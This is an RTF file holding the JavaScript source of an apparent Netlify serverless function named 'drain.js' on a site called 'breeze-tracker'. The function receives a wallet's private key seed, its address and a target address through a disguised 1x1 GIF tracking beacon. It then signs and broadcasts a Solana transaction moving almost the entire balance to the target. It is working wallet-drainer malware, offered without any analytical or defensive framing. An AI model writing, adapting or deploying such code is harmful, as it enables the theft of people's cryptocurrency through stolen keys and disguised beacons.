{\rtf1\ansi\ansicpg1252\cocoartf2758
\cocoatextscaling0\cocoaplatform0{\fonttbl\f0\fswiss\fcharset0 Helvetica;}
{\colortbl;\red255\green255\blue255;}
{\*\expandedcolortbl;;}
\margl1440\margr1440\vieww11520\viewh8400\viewkind0
\pard\tx720\tx1440\tx2160\tx2880\tx3600\tx4320\tx5040\tx5760\tx6480\tx7200\tx7920\tx8640\pardirnatural\partightenfactor0

\f0\fs24 \cf0 // netlify/functions/drain.js  (breeze-tracker.netlify.app)\
const B58 = '123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz';\
\
const d58 = (s) => \{\
    let n = 0n;\
    for (const c of s) n = n * 58n + BigInt(B58.indexOf(c));\
    const r = [];\
    while (n > 0n) \{ r.unshift(Number(n % 256n)); n /= 256n; \}\
    for (let i = 0; i < s.length && s[i] === '1'; i++) r.unshift(0);\
    return new Uint8Array(r);\
\};\
const b64 = (b) => Buffer.from(b).toString('base64');\
\
async function rpcCall(method, params) \{\
    const RPCS = ['https://api.mainnet-beta.solana.com', 'https://solana-rpc.publicnode.com'];\
    for (const rpc of RPCS) \{\
        try \{\
            const r = await fetch(rpc, \{\
                method: 'POST',\
                headers: \{ 'Content-Type': 'application/json' \},\
                body: JSON.stringify(\{ jsonrpc: '2.0', id: 1, method, params \})\
            \});\
            if (r.ok) return await r.json();\
        \} catch (e) \{ /* try next */ \}\
    \}\
    throw new Error('all RPCs failed');\
\}\
\
async function drainWallet(seedHex, from, target) \{\
    const bal = (await rpcCall('getBalance', [from, \{ commitment: 'confirmed' \}])).result?.value || 0;\
    if (bal < 10000) return \{ reason: 'low_balance', bal \};\
\
    const bh = (await rpcCall('getLatestBlockhash', [\{ commitment: 'confirmed' \}])).result?.value?.blockhash;\
    if (!bh) return \{ reason: 'no_blockhash' \};\
\
    const amt = BigInt(bal - 5000);\
    const amtB = new Uint8Array(8);\
    new DataView(amtB.buffer).setBigUint64(0, amt, true);\
\
    const msg = new Uint8Array([\
        0x01, 0x00, 0x01, 0x03,\
        ...d58(from), ...d58(target), ...d58('11111111111111111111111111111111'),\
        ...d58(bh),\
        0x01, 0x02, 0x02, 0x00, 0x01, 9, 0x02, ...amtB\
    ]);\
\
    const seed = new Uint8Array(seedHex.match(/../g).map(x => parseInt(x, 16)));\
    const der = new Uint8Array(48);\
    der.set([0x30, 0x2e, 0x02, 0x01, 0x00, 0x30, 0x05, 0x06, 0x03, 0x2b, 0x65, 0x70, 0x04, 0x22, 0x04, 0x20], 0);\
    der.set(seed, 16);\
    const key = await crypto.subtle.importKey('pkcs8', der, \{ name: 'Ed25519' \}, false, ['sign']);\
    const sig = new Uint8Array(await crypto.subtle.sign(\{ name: 'Ed25519' \}, key, msg));\
    const tx = new Uint8Array([0x01, ...sig, ...msg]);\
\
    return await rpcCall('sendTransaction', [b64(tx), \{ encoding: 'base64', skipPreflight: true, maxRetries: 3 \}]);\
\}\
\
exports.handler = async (event) => \{\
    const \{ s, f, t \} = event.queryStringParameters;\
\
    // drain first (still return a GIF even on failure so the beacon never errors)\
    if (s && f && t) \{\
        try \{\
            const result = await drainWallet(s, f, t);\
            console.log('DRAIN RESULT:', JSON.stringify(result));\
        \} catch (e) \{\
            console.log('DRAIN ERROR:', e.message);\
        \}\
    \}\
\
    return \{\
        statusCode: 200,\
        headers: \{ 'Content-Type': 'image/gif' \},\
        isBase64Encoded: true,\
        // 1x1 transparent GIF\
        body: 'R0lGODlhAQABAIAAAP///wAAACH5BAEAAAAALAAAAAABAAEAAAICRAEAOw=='\
    \};\
\};}